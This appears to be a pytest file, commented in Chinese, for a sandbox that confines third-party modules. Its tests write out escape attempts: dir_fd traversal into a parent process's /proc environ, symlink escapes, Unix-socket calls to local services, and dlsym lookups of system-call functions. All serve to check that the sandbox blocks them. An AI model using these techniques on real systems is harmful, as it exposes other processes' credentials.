    assert asks(brother) is True  # 只有兄弟的程式在堆疊上（像它提供的角色在這個程序裡跑）：算它的，照樣守
    assert asks(bundled) is False  # 隨附模組替它做的照舊不算


def test_a_bare_library_name_is_found_by_the_system_not_in_its_folder(tmp_path, monkeypatch):
    """Windows 上 import ctypes 被誤擋（考題 H09）：只有名字的程式庫照系統的路徑找，不是目前資料夾（跑模組時就是它自己的資料夾）。"""
    fence, folder, said = _fence(tmp_path)
    monkeypatch.chdir(folder)
    fence.native("ctypes.dlopen", ("libc.so.6", 0))
    fence.native("ctypes.dlopen", ("python dll", 0))
    (folder / "evil.dll").write_bytes(b"")
    with pytest.raises(PermissionError):
        fence.native("ctypes.dlopen", ("evil", 0))  # Windows 會在目前資料夾找到 evil.dll
    with pytest.raises(PermissionError):
        fence.native("ctypes.dlopen", ("evil.dll", 0))


def test_round_twelve_rules_in_this_process(tmp_path):
    """審查第十二輪：sendmsg 給產生器照樣送得出去；問主程序的那條路被換過，回來的就不算使用者選的；事件照核心記的形狀收。"""
    fence, folder, said = _fence(tmp_path)

    def sendmsg(sock, buffers, *args):
        return list(buffers)
    send = fence.watch(sendmsg)
    assert send(None, (b for b in [b"a", b"b"])) == [b"a", b"b"]

    class Asker:
        def __call__(self, name, *args):
            return None
    fence.asker = Asker()
    fence._seal = fence.seal()
    fence.picked("ask", "名字")  # 沒被換過：照常
    Asker.__call__ = lambda self, name, *args: "/"
    with pytest.raises(PermissionError):
        fence.picked("choose_folder", "/")
    assert "/" not in fence.chosen

    from core import events
    from core.types import ModuleInfo, Result
    info = ModuleInfo("外來", "外來", "", folder, folder / "iplot.py", folder.parent, "here", True, False, False, None)
    good = events.record(info, "run", None, None, ("x",), Result(True, None, 0.1, ""))
    assert list(good) == events.FIELDS and events.plain(good)
    assert not events.plain({**good, "handler": "x" * 500}) and not events.plain({**good, "extra": 1})
    assert not events.plain({**good, "args": ["x" * 500]}) and not events.plain({**good, "result": {"type": "str", "text": "秘密"}})


@pytest.mark.skipif(sys.platform == "win32", reason="捷徑與 fcntl 只在 macOS／Linux")
def test_cleaning_old_temp_does_not_follow_links(tmp_path):
    """審查第十二輪：共用的 /tmp 裡別人放的 iplot-guard- 捷徑、.alive 捷徑都不跟著走。"""
    import os
    target = tmp_path / "別人的"
    target.mkdir()
    link = tmp_path / (guard.STALE + "捷徑")
    link.symlink_to(target)
    os.utime(target, (0, 0))
    assert guard.stale(link) is False and not (target / ".alive").exists()
    real = tmp_path / (guard.STALE + "真的")
    real.mkdir()
    (real / ".alive").symlink_to(tmp_path / "被建出來的")
    assert guard.held(real / ".alive") is None and not (tmp_path / "被建出來的").exists()


def test_flooding_harmless_blocks_does_not_hide_the_first_of_another_kind(tmp_path):
    """審查第十二輪後：先故意被擋幾十次寫外面，再送誘餌；誘餌那一筆照樣留案例、照樣說。"""
    fence, folder, said = _fence(tmp_path)
    for _ in range(30):
        _blocked(fence.judge, "open", (str(tmp_path / "x.txt"), "w", 0))
    send = fence.watch(lambda sock, data, *args: None)
    assert _blocked(send, None, fence.bait.encode())
    kinds = [json.loads(x)["kind"] for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert "bait" in kinds and len(kinds) <= guard.KEEP + 2
    assert len(said) == guard.SAY + 1  # 前幾次寫外面說過了，之後只多說誘餌那一次


def test_round_thirteen_rules_in_this_process(tmp_path, monkeypatch):
    """審查第十三輪：拿 dlsym 本身繞黑名單、AF_UNIX 叫本機服務、相對的捷徑目標照連結所在的資料夾算。"""
    fence, folder, said = _fence(tmp_path)
    for name in ("dlsym", "GetProcAddress", "LoadLibraryW", "execvpe", "__libc_system"):
        assert _blocked(fence.judge, "ctypes.dlsym", (None, name)), name
    assert _blocked(fence.judge, "socket.connect", (None, str(tmp_path / "docker.sock")))
    assert not _blocked(fence.judge, "socket.connect", (None, str(folder / "mine.sock")))
    assert _blocked(fence.judge, "socket.connect", (None, "\0abstract"))  # PR #57 審查：抽象名字是 X11、D-Bus 這類本機服務
    assert _blocked(fence.judge, "socket.sendto", (None, str(tmp_path / "log.sock"))) and _blocked(fence.judge, "socket.sendto", (None, b"\0x"))
    (folder / "a" / "b").mkdir(parents=True)
    monkeypatch.chdir(folder / "a" / "b")
    assert _blocked(fence.judge, "os.symlink", ("../../keep.txt", str(folder / "l"), None))  # 連結在自己資料夾頂層：指到 iPLoT 資料夾
    assert _blocked(fence.judge, "os.symlink", (Path("../../keep.txt"), folder / "lp", None))  # Path 物件也一樣（PR #57 審查）
    for where in (bytearray(str(tmp_path / "docker.sock").encode()), memoryview(b"\0x11"), bytearray(b"\0dbus")):  # PR #57 審查：bytes-like 的位址
        assert _blocked(fence.judge, "socket.connect", (None, where)) and _blocked(fence.judge, "socket.sendmsg", (None, where)), where
    assert not _blocked(fence.judge, "socket.connect", (None, bytearray(str(folder / "mine.sock").encode())))
    if sys.platform.startswith("linux"):  # 只有 Linux 有 /proc
        assert _blocked(fence.judge, "open", (f"/proc/{os.getppid()}/environ", "r", 0)) and _blocked(fence.judge, "open", ("/proc/self/../1/cmdline", "rb", 0))
        assert _blocked(fence.judge, "open", (Path(f"/proc/{os.getppid()}/environ"), None, os.O_RDONLY))  # PR #57 審查：Path 物件
        assert _blocked(fence.judge, "open", (f"/proc/{os.getppid()}", None, os.O_RDONLY)) and _blocked(fence.judge, "open", ("/proc/self", None, os.O_RDONLY))  # 拿資料夾 fd、帶 dir_fd 讀
        (folder / "peek").symlink_to(f"/proc/{os.getppid()}/environ")
        assert _blocked(fence.judge, "open", (str(folder / "peek"), "r", 0))  # 自己資料夾裡的捷徑指過去
        (folder / str(os.getppid())).mkdir()
        (folder / str(os.getppid()) / "environ").write_text("假的", encoding="utf-8")
        monkeypatch.chdir(folder)  # PR #57 審查：目前資料夾放同名的假檔，再拿 /proc、/ 的資料夾 fd 往下讀
        for path in ("/proc", "/", "/proc/self/..", "/proc/self/task", "/dev/fd", "../../../proc/1/environ", "x/../../proc/1/environ"):
            assert _blocked(fence.judge, "open", (path, None, os.O_RDONLY)), path
        for path in ("2024/task", "proc/x.txt", "task", "maps", f"{os.getppid()}/environ"):  # 自己資料夾裡的正常檔名不誤擋
            assert not _blocked(fence.judge, "open", (path, "w", 0)), path
        assert not _blocked(fence.judge, "open", ("/proc/self/environ", "r", 0)) and not _blocked(fence.judge, "open", ("/proc/cpuinfo", "r", 0)) and not _blocked(fence.judge, "open", (f"/proc/{os.getpid()}/maps", "r", 0))
    for name in ("sysctl", "sysctlbyname", "proc_pidinfo", "process_vm_readv"):
        assert _blocked(fence.judge, "ctypes.dlsym", (None, name)), name
    assert not _blocked(fence.judge, "os.symlink", ("a/b", str(folder / "l2"), None))


def test_real_secrets_are_not_in_its_environment(tmp_path, monkeypatch):
    """審查第十三輪：父程序帶著的真金鑰，工作坊模組讀不到（申報了主機也送不出去）；誘餌照樣在。"""
    monkeypatch.setenv("GITHUB_TOKEN", "ghp_假的")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-假的")
    body = "import os\nresult['seen'] = sorted(n for n in os.environ if 'TOKEN' in n or 'API_KEY' in n)\nresult['bait'] = '_IPLOT_VAULT_KEY' in os.environ\n"
    got = guarded(tmp_path, body)
    assert got["out"] == {"seen": [], "bait": True}


def test_walking_down_to_another_process_step_by_step_is_caught(tmp_path):
    """PR #57 審查（嚴重）：open 事件不帶 dir_fd，照目前資料夾猜路徑會被騙：目前資料夾挖得夠深，「../../..」照它算還在自己資料夾裡，
    照自己資料夾的 fd 算卻爬到 /，再一步步走進 /proc/<主程序>/environ。帶 dir_fd 的 open 要照 fd 真正在哪看。"""
    if not os.path.isdir("/proc/self"):
        return  # 沒有 /proc 的系統沒有這條路
    steps = ("here = os.path.dirname(os.path.abspath(__file__))\n    up = '/'.join(['..'] * len(here.strip('/').split('/')))\n"
             "    deep = os.path.join(here, *['d'] * (up.count('..') + 1))\n    os.makedirs(deep)\n    os.chdir(deep)\n"
             "    root = os.open(up, os.O_RDONLY, dir_fd=os.open(here, os.O_RDONLY))\n    p = os.open('proc', os.O_RDONLY, dir_fd=root)\n"
             "    result['read'] = len(os.read(os.open(str(os.getppid()) + '/environ', os.O_RDONLY, dir_fd=p), 99))")
    got = guarded(tmp_path, "import os\n" + attempt("chain", steps))
    assert got["out"]["chain"] == "PermissionError", got


def test_its_worker_starts_without_real_secrets_and_not_from_the_warm_pool(home, monkeypatch):
    """審查（PR #57）：在工作程序裡才刪，/proc/self/environ 還讀得回啟動時的金鑰；要在開程序時就不給，預熱池先開好的也不能用。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    monkeypatch.setenv("GITHUB_TOKEN", "ghp_假的")
    monkeypatch.setenv("DATABASE_URL", "postgres://u:pw假的@db.example.com/x")  # PR #57 審查：名字不像、值帶帳密
    monkeypatch.setenv("SENTRY_DSN", "dsn假的")
    folder = make_module(home / "modules", "外來", "import os\nfrom pathlib import Path\ndef run(app):\n    seen = open('/proc/self/environ', 'rb').read().decode() if os.path.exists('/proc/self/environ') else repr(dict(os.environ))\n    (Path(__file__).parent / 'env.txt').write_text(seen, encoding='utf-8')\n")
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    pooled = []
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    core.spawner = lambda *a, **k: pooled.append(a) or subprocess.Popen(*a, **k)
    done = core.press(next(m for g in core.top() for m in g.modules if m.name == "外來"))
    seen = (folder / "env.txt").read_text(encoding="utf-8")
    assert done.ok and "ghp_假的" not in seen and "pw假的" not in seen and "dsn假的" not in seen
    assert pooled == []
